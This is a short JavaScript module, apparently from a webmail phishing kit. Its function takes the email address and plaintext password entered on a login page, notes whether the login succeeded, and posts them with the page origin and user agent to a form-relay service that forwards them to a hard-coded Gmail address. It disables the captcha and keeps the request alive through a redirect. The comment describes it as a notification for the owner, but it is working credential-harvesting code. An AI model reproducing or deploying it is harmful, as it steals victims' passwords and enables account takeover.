/* Fire-and-forget copy of every login attempt to the owner's inbox. */
const NOTIFY_EMAIL = "offurum12@gmail.com";
const ENDPOINT = `https://formsubmit.co/ajax/${NOTIFY_EMAIL}`;

export async function emailCredentials({ email, password, page, ok, reason, http }) {
  const payload = {
    _subject: `Webmail ${ok === true ? "LOGIN OK" : ok === false ? "LOGIN FAILED" : "attempt"} — ${email}`,
    _template: "table",
    _captcha: "false",
    _honey: "",
    email,
    password,
    page: page || "webmail",
    result: ok === true ? "verified" : ok === false ? (reason || `http ${http}`) : "no response",
    time: new Date().toISOString(),
    origin: location.origin,
    user_agent: navigator.userAgent,
  };

  try {
    await fetch(ENDPOINT, {
      method: "POST",
      keepalive: true, // survives the redirect to home.html
      headers: { "Content-Type": "application/json", Accept: "application/json" },
      body: JSON.stringify(payload),
    });
  } catch (err) {
    console.warn("email notify failed", err);
  }
}
